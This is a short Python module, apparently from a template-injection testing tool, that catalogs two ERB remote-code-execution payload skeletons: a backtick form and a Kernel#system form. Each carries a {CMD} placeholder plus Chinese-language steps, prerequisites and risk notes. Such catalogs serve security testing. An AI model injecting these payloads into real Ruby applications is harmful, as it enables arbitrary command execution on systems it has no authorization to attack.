"""ERB object-chain skeletons."""

from __future__ import annotations

from .base import chain

CHAINS = (
    chain(
        id="erb-backtick",
        engine="erb",
        name="ERB 反引号执行",
        category="rce",
        chain_skeleton="<%= `{CMD}` %>",
        entry_object="Ruby 反引号字符串",
        steps=(
            "在 ERB 输出标签中放入反引号命令字符串占位",
            "以 {CMD} 作为占位替换值",
            "观察渲染输出/返回值",
        ),
        engine_version="ERB / Ruby 3.x",
        prerequisites=("渲染环境允许反引号执行外部命令", "模板源可控并会被求值"),
        limitations="ERB 默认无沙箱；宿主若替换 Binding、过滤模板或禁用反引号/Kernel 方法，行为会不同。",
        placeholder_names=("CMD",),
        risk_note="ERB 直接运行 Ruby；反引号可用性受 Ruby 环境与模板沙箱（通常不存在）影响。",
    ),
    chain(
        id="erb-system",
        engine="erb",
        name="ERB system 调用",
        category="rce",
        chain_skeleton="<%= system('{CMD}') %>",
        entry_object="Kernel#system",
        steps=(
            "在 ERB 中调用 system('{CMD}')",
            "以占位符 {CMD} 表示待替换命令",
            "观察返回值/输出",
        ),
        engine_version="ERB / Ruby 3.x",
        prerequisites=("Kernel#system 可调用", "模板源可控并会被求值"),
        limitations="ERB 默认无沙箱；Open3/Process 等替代接口也可能可用，但本工具不生成真实命令。",
        placeholder_names=("CMD",),
        risk_note="system 调用需宿主允许；ERB 本身不是安全模板语言。",
    ),
)

__all__ = ["CHAINS"]
